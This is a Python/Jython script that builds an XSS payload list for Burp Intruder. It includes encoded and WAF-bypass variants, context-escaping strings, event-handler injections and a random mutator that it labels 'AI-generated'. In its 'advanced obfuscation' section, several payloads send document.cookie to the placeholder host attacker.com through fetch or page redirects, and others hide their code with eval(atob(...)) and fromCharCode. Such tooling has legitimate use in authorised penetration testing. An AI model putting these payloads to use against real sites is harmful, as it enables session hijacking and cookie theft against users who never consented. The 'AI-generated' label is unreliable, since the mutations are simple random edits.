# burp_payload_generator.py - Jython-compatible payload generator
import base64
import random
import re
import sys
from java.util import List, ArrayList

class PayloadGenerator:
    def __init__(self):
        self.payloads = self._generate_all_payloads()
        self.index = 0
    
    def _generate_all_payloads(self):
        """Generate comprehensive payload list"""
        payloads = []
        
        # 1. Basic XSS
        basic = [
            '<script>alert(1)</script>',
            '<img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            '<body onload=alert(1)>',
            '<iframe onload=alert(1)>'
        ]
        payloads.extend(basic)
        
        # 2. Encoded variants
        for p in basic:
            payloads.append(self._url_encode(p))
            payloads.append(self._double_encode(p))
            payloads.append(self._html_entity(p))
            payloads.append(self._base64_encode(p))
            payloads.append(self._unicode_escape(p))
        
        # 3. WAF bypass variants
        waf_bypass = [
            '<ScRiPt>alert(1)</ScRiPt>',
            '<img/src=x/onerror=alert(1)>',
            '<svg/onload=alert`1`>',
            '<img src="x" onerror="alert(1)">',
            '<svg/onload=alert(1)//>',
            '<img src=x onerror=alert(1)>'
        ]
        payloads.extend(waf_bypass)
        
        # 4. Context-specific
        context = [
            '";alert(1);//',
            '\'-alert(1)-\'',
            '}</script><script>alert(1)',
            '<?php echo "xss"; ?>',
            '<% print("xss") %>'
        ]
        payloads.extend(context)
        
        # 5. Event handlers
        events = ['onload', 'onerror', 'onclick', 'onmouseover', 'onfocus', 'onblur', 'onchange', 'onsubmit']
        
        for event in events:
            payloads.append('<div ' + event + '=alert(1)>x</div>')
            payloads.append('<input ' + event + '=alert(1)>')
            payloads.append('<img src=x ' + event + '=alert(1)>')
        
        # 6. Advanced obfuscation
        advanced = [
            '<svg/onload=fetch("//attacker.com/"+document.cookie)>',
            '<img src=x onerror="window.location=\'//attacker.com/?\'+document.cookie">',
            '<script>document.location="//attacker.com/"+document.cookie</script>',
            '<img src=x onerror="eval(atob(\'YWxlcnQoMSk=\'))">',
            '<svg/onload="eval(String.fromCharCode(97,108,101,114,116,40,49,41))">'
        ]
        payloads.extend(advanced)
        
        return payloads
    
    def _url_encode(self, data):
        result = ''
        for c in data:
            if c.isalnum() or c in '-_.~':
                result += c
            else:
                result += '%' + format(ord(c), '02X')
        return result
    
    def _double_encode(self, data):
        return self._url_encode(self._url_encode(data))
    
    def _html_entity(self, data):
        result = ''
        for c in data:
            if c in '<>"\'&':
                result += '&#x' + format(ord(c), 'X') + ';'
            else:
                result += c
        return result
    
    def _base64_encode(self, data):
        return base64.b64encode(data.encode('utf-8')).decode('utf-8')
    
    def _unicode_escape(self, data):
        result = ''
        for c in data:
            result += '\\u' + format(ord(c), '04X')
        return result
    
    def get_payloads(self):
        return self.payloads
    
    def get_ai_generated(self, count=20):
        """Get AI-generated payloads"""
        ai_payloads = []
        seed_payloads = self.payloads[:20]
        
        for _ in range(count):
            base = random.choice(seed_payloads)
            mutated = self._mutate_payload(base)
            ai_payloads.append(mutated)
        
        return ai_payloads
    
    def _mutate_payload(self, payload):
        """Mutate payload using AI-like techniques"""
        mutations = [self._case_mutate, self._space_mutate, self._comment_mutate, self._substitute_mutate]
        
        for _ in range(random.randint(1, 3)):
            mutation = random.choice(mutations)
            payload = mutation(payload)
        
        return payload
    
    def _case_mutate(self, payload):
        result = []
        for c in payload:
            if c.isalpha() and random.random() < 0.3:
                if random.random() < 0.5:
                    result.append(c.upper())
                else:
                    result.append(c.lower())
            else:
                result.append(c)
        return ''.join(result)
    
    def _space_mutate(self, payload):
        parts = []
        for c in payload:
            parts.append(c)
            if random.random() < 0.1 and c in '<>=':
                parts.append(' ' * random.randint(1, 3))
        return ''.join(parts)
    
    def _comment_mutate(self, payload):
        if '<' in payload and '>' in payload:
            parts = payload.split('>')
            if len(parts) >= 2:
                parts[0] = parts[0] + '<!--' + 'x' * random.randint(1, 5) + '-->'
                return '>'.join(parts)
        return payload
    
    def _substitute_mutate(self, payload):
        substitutes = {
            '<': ['&lt;', '&#x3C;', '%3C', '\\u003C'],
            '>': ['&gt;', '&#x3E;', '%3E', '\\u003E'],
            '"': ['&quot;', '&#x22;', '%22', "'"],
            "'": ['&#x27;', '%27', '"'],
            '=': ['&#x3D;', '%3D']
        }
        
        for char, repl in substitutes.items():
            if char in payload and random.random() < 0.3:
                payload = payload.replace(char, random.choice(repl))
        
        return payload

# Burp Intruder integration - must be at top level for Jython
def generate_burp_payloads():
    generator = PayloadGenerator()
    
    # Print payloads for Burp Intruder
    print("# Basic XSS Payloads")
    for payload in generator.get_payloads()[:100]:
        print(payload)
    
    print("\n# AI-Generated Payloads")
    for payload in generator.get_ai_generated(20):
        print(payload)

# For direct execution
if __name__ == '__main__':
    generate_burp_payloads()
